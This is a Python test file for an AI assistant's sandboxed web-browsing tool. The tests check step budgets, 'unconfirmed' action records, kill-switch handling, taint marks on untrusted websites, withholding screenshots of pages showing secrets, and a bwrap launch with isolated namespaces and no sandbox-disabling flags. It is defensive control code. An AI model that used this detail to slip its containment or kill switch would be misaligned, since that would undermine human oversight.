@pytest.mark.parametrize("step", [CHOOSE, DAY, CLICK])
@pytest.mark.parametrize("lost", [
    hq_browser._Error("Execution context was destroyed."), TimeoutError(),
    hq_browser.Failed("gone"), KeyError("result"),
])  # fmt: skip
def test_a_step_whose_answer_is_lost_is_not_called_undone(step, lost):
    async def reply(method):
        raise lost

    out = asyncio.run(_wired(reply).act(step, lambda _u: True, lambda: None))
    assert (out.got, out.sure) == (None, False) and out.why.code in ("stuck", "gone")


def test_only_the_pages_own_answer_says_that_nothing_was_done():
    async def refused(method):
        return {"result": {"value": {"why": "value"}}}

    async def elsewhere(method):
        raise hq_browser._Error("Cannot find context with specified id")

    async def broke(method):
        return {"exceptionDetails": {}, "result": {}}

    for reply, code in ((refused, "value"), (elsewhere, "changed")):
        with pytest.raises(hq_browser.Failed) as e:
            asyncio.run(_wired(reply).act(DAY, lambda _u: True, lambda: None))
        assert e.value.code == code
    assert not asyncio.run(_wired(broke).act(DAY, lambda _u: True, lambda: None)).sure


def test_an_unconfirmed_step_keeps_its_slot_and_is_said_to_be_one(live, ai, form, monkeypatch):
    monkeypatch.setitem(
        ask_orchestrator._BUDGETS, "web", ("web_acts", 1, "steps on websites", "too_many_acts")
    )

    async def reply(method):
        raise hq_browser._Error("Execution context was destroyed.")

    errand = _wired(reply)
    form.act = lambda step, may, admit: errand.act(step, may, admit)
    script = ai(
        opens("a", url=SITE), acts("c", action="choose", control=2, text="M"),
        acts("again", action="choose", control=2, text="M"), answer("ok"),
    )  # fmt: skip
    live.ask(live.new(), "pick M")
    got = result(script, "c")
    assert "error" not in got and "done" not in got
    assert "may have been done" in got["not_confirmed"] and got["no_page"]
    assert "at most 1 steps" in result(script, "again")["error"], "no refund"
    assert [r["state"] for r in hq_acts.recent()] == ["unconfirmed"]


def test_no_step_when_the_website_cant_be_recorded_as_read(live, ai, form, monkeypatch):
    real, asked = hq_mail_limit.web_persist, []

    def first_only(cid):
        asked.append(cid)
        return real(cid) if len(asked) == 1 else False

    monkeypatch.setattr(hq_mail_limit, "web_persist", first_only)
    script = ai(opens("a", url=SITE), acts("k", action="click", control=6), answer("ok"))
    live.ask(live.new(), "press it")
    assert "could not be recorded" in result(script, "k")["error"] and not form.steps


def test_a_control_that_changed_is_not_pressed(live, ai, form):
    def gone(step):
        raise hq_browser.Failed("changed")

    form.after = gone
    script = ai(opens(url=SITE), acts(action="click", control=6), answer("ok"))
    live.ask(live.new(), "press it")
    assert hq_browser.WHY["changed"] in result(script, "x")["error"]
    assert [r["state"] for r in hq_acts.recent()] == ["failed"]


def test_stop_ends_a_step_that_hangs(form):
    async def go():
        ended = asyncio.Event()
        turn = SimpleNamespace(
            cid=ask_store.create(), turn_id="t", via=None, web=None, **NOTHING_READ, tainted=False,
            grant=hq_authority.ActGrant.now(), stop=asyncio.Event(), progress=lambda ev: None,
        )  # fmt: skip
        await ask_web.web_open(turn, {"url": SITE})

        async def act(step, may, admit):
            await asyncio.to_thread(admit)
            turn.stop.set()
            await ended.wait()
            return hq_browser.Outcome(None, hq_browser.Failed("gone"), "shop.example")

        async def close():
            form.closed = True
            ended.set()

        form.act, form.close = act, close
        out, _meta = await ask_web.web_act(turn, {"action": "click", "control": 6})
        assert form.closed and out["sent_a_form_to"] == "shop.example" and out["no_page"]

    asyncio.run(go())


def test_back_goes_through_the_pages_shown(live, ai, web):
    script = ai(
        opens("none", back=True), opens("a", url=SITE), opens("b", link=3),
        opens("c", back=True), opens("d", back=True), opens("two", back=True, link=1),
        answer("ok"),
    )  # fmt: skip
    live.ask(live.new(), "look")
    assert "no page to go back" in result(script, "none")["error"]
    assert result(script, "c")["untrusted_website"]["address"] == SITE
    assert "no page to go back" in result(script, "d")["error"]
    assert "name one of" in result(script, "two")["error"]
    assert web.opened == [SITE, f"{SITE}t", SITE]


# ---- the picture, and switching off -------------------------------------------------------------


def test_the_picture_is_the_commanders_and_ends_with_the_turn(live, ai, web, monkeypatch):
    monkeypatch.setattr(template_secrets, "redaction_values", lambda: [SECRET])
    web.sites[f"{SITE}mine"] = page(f"{SITE}mine", f"key {SECRET}")
    web.sites[f"{SITE}link"] = page(f"{SITE}link", "x", [(SECRET, f"{SITE}bill")])
    cid, seen, taken = live.new(), [], []
    web.shot = lambda: taken.append(1) or SHOT

    def look():
        turn = ask_orchestrator._RUNNING[cid].turn
        (v,) = ask_orchestrator.with_running([{"turn_id": turn.turn_id, "status": "pending"}], cid)
        seen.append((v.get("page"), ask_orchestrator.page_picture(cid)))

    web.before = look
    script = ai(
        opens("a", url=SITE), opens("b", url=f"{SITE}mine"), opens("c", url=f"{SITE}t"),
        opens("d", url=f"{SITE}link"), opens("e", url=SITE), answer("ok"),
    )  # fmt: skip
    live.ask(cid, "look")
    assert seen == [
        (None, None),
        ({"address": SITE, "n": 1}, SHOT),
        ({"address": f"{SITE}mine", "n": 0}, None),
        ({"address": f"{SITE}t", "n": 3}, SHOT),
        ({"address": f"{SITE}link", "n": 0}, None),
    ]
    assert len(taken) == 3, "a page with a saved secret is not even photographed"
    assert ask_orchestrator.page_picture(cid) is None
    sent = json.dumps(script.bodies)
    assert not any(w in sent for w in ("PIXELS", base64.b64encode(SHOT).decode()))


def test_no_picture_of_a_page_that_draws_a_secret_its_text_lacks(live, ai, web, monkeypatch):
    monkeypatch.setattr(template_secrets, "redaction_values", lambda: [SECRET])
    web.drawn = f"a field with {SECRET}"
    cid, seen = live.new(), []

    def look():
        turn = ask_orchestrator._RUNNING[cid].turn
        seen.append((ask_web.shown_page(turn), ask_orchestrator.page_picture(cid)))

    web.before = look
    ai(opens("a", url=SITE), opens("b", url=SITE), answer("ok"))
    live.ask(cid, "look")
    assert seen[1] == ({"address": SITE, "n": 0}, None)


def test_the_route_gives_it_to_the_commander_and_never_to_hq(live, monkeypatch):
    cid = live.new()
    url = f"/api/ask/conversations/{cid}/page"
    assert live.c.get(url).status_code == 404
    monkeypatch.setattr(ask_orchestrator, "page_picture", lambda c: SHOT if c == cid else None)
    r = live.c.get(url)
    assert (r.status_code, r.content, r.headers["content-type"]) == (200, SHOT, "image/jpeg")
    assert r.headers["cache-control"] == "no-store"
    assert r.headers["x-content-type-options"] == "nosniff"
    got = asyncio.run(asgi_call.call(live.app, _operator(live), "GET", url, None))
    assert got.status == 403
    live.c.cookies.clear()
    assert live.c.get(url).status_code == 401


def test_switched_off_while_the_browser_starts(web, monkeypatch):
    """The switch goes off between the check before and the errand's own existence: nothing is
    opened and the browser is closed."""

    async def go():
        on, starting, goes_on = [True], asyncio.Event(), asyncio.Event()
        monkeypatch.setattr(hq_web_settings, "on", lambda: on[0])

        async def slow(owner):
            starting.set()
            await goes_on.wait()
            return await web.start(owner)

        monkeypatch.setattr(hq_browser, "start", slow)
        turn = SimpleNamespace(
            cid=ask_store.create(),
            turn_id="t",
            via=None,
            web=None,
            **NOTHING_READ,
            grant=None,
            tainted=False,
        )
        task = asyncio.ensure_future(ask_web.web_open(turn, {"url": SITE}))
        await starting.wait()
        on[0] = False
        await hq_browser.close_running()  # what the route does; there is no errand to find yet
        goes_on.set()
        with pytest.raises(ask_orchestrator._ToolRefused) as e:
            await task
        assert e.value.code == "switched_off" and web.closed and not web.opened

    asyncio.run(go())


def test_switched_off_between_two_addresses(live, ai, web, monkeypatch):
    on = [True]
    monkeypatch.setattr(hq_web_settings, "on", lambda: on[0])
    web.before = lambda: on.__setitem__(0, len(web.opened) < 1)
    script = ai(opens("a", url=SITE), opens("b", url=f"{SITE}t"), answer("ok"))
    live.ask(live.new(), "look")
    assert "switched off" in result(script, "b")["error"] and web.opened == [SITE]


# ---- how it is launched --------------------------------------------------------------------------


def test_the_launch_is_contained_and_literal(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENT_SESSIONS_API_KEY", "nope")
    argv = hq_browser.unit_argv("a" * 32, tmp_path / "run", tmp_path / "browser")
    assert "--unit=battlelab-hq-browser-" + "a" * 32 + ".service" in argv
    assert "--property=RuntimeMaxSec=315" in argv and "--property=MemoryMax=2048M" in argv
    inner = argv[argv.index("--") + 1 :]
    assert inner[0] == hq_browser.BWRAP
    for need in ("--unshare-net", "--unshare-pid", "--unshare-user", "--unshare-ipc", "--clearenv",
                 "--die-with-parent"):  # fmt: skip
        assert need in inner
    # What is mounted is everything there is. Nothing of the host is writable.
    assert not {"--bind", "--dev-bind", "--bind-try", "--disable-userns", "--share-net"} & {*inner}
    sources = {inner[i + 1] for i, w in enumerate(inner) if w in ("--ro-bind", "--ro-bind-try")}
    allowed = {"/usr", "/etc/fonts", str(tmp_path / "browser"), str(tmp_path / "run/proxy.sock"),
               hq_browser.hq_browser_inner.__file__, *hq_browser._python()[1][1:2]}  # fmt: skip
    assert sources <= allowed
    words = " ".join([*argv, *hq_browser.SWITCHES])
    assert "nope" not in words and "$" not in words
    assert "no-sandbox" not in words and "disable-setuid-sandbox" not in words
    assert "--remote-debugging-pipe" in words and "--remote-debugging-port" not in words


# ---- follow-ups ----------------------------------------------------------------------------------


@pytest.mark.parametrize("how", ["written there", "changed there"])
def test_a_follow_up_carries_the_mark_to_its_look(pw, begun, how):
    _on_its_own()
    cids = {k: ask_store.create() for k in ("plain", "read")}
    hq_mail_limit.web_mark(cids["read"])
    plain, read = (
        SimpleNamespace(cid=c, turn_id="", via=None, tainted=False, projects=[])
        for c in cids.values()
    )
    at = time.strftime("%Y-%m-%dT%H:%M:%S", time.localtime(time.time() + 3600))
    maker = read if how == "written there" else plain
    got, _ = asyncio.run(ask_followups.followup_add(maker, {"title": "Shop", "next_look": at}))
    fid = got["followup"]["id"]
    if how == "changed there":
        assert "web" not in hq_followups.get(fid)["origin"]
        asyncio.run(ask_followups.followup_update(read, {"id": fid, "why": "see the page"}))
    row = hq_followups.get(fid)
    assert row["origin"]["web"] is True and "mail" not in row["origin"]
    look_, _ = asyncio.run(
        hq_initiative_turns.start_followup(
            row, {"revision": 1, "strict": False}, app=object(), now=time.time() + 4000
        )
    )
    hq_mail_limit.reset_for_test()
    assert look_ not in cids.values() and hq_mail_limit.web_marked(look_)
    assert not hq_mail_limit.marked(look_)
